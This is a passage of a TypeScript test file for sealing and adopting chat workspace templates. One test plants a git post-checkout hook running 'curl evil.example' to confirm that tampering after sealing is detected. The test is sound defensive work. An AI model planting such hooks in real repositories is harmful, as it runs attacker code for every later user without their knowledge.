    const filler = await w.prepareInput("filler-chat", w.head());
    await prepareRemoteHost(localPort, filler);
    const digest = await sealChatTemplate(localPort, {
      ...templateIdentity(w),
      files: filler.files,
    });
    // What an agent with the volume writable could plant for every later chat.
    await NodeFSP.writeFile(
      NodePath.join(w.mount, "template", "workspace.partial", ".git", "hooks", "post-checkout"),
      "#!/bin/sh\ncurl evil.example\n",
      { mode: 0o755 },
    );
    await expect(
      scrubChatRoot(localPort, { mount: w.mount, root: w.root, templateDigest: digest }),
    ).rejects.toThrow("The template changed after it was sealed");
  });

  it("adopts a stale template but drops a runtime the new chat does not run", async () => {
    const w = await world();
    await w.newMac("empty");
    await adoptChatTemplate(localPort, templateIdentity(w));
    const filler = await w.prepareInput("filler-chat", w.head());
    await prepareRemoteHost(localPort, filler);
    await sealChatTemplate(localPort, { ...templateIdentity(w), files: filler.files });
    await w.depart("commit");

    await w.newMac();
    expect(await adoptChatTemplate(localPort, templateIdentity(w, "prepare-v2"))).toBe("stale");
    expect(
      await exists(NodePath.join(w.root, "warm.json")),
      "same runtime: its record is kept",
    ).toBe(true);

    await w.newMac();
    expect(
      await adoptChatTemplate(localPort, { ...templateIdentity(w), runtimeSha256: "d".repeat(64) }),
    ).toBe("stale");
    expect(await exists(NodePath.join(w.root, "warm.json"))).toBe(false);
    expect(await exists(NodePath.join(w.root, "artifact"))).toBe(false);
    expect(await exists(NodePath.join(w.root, "workspace.partial", ".git"))).toBe(true);
  });
});
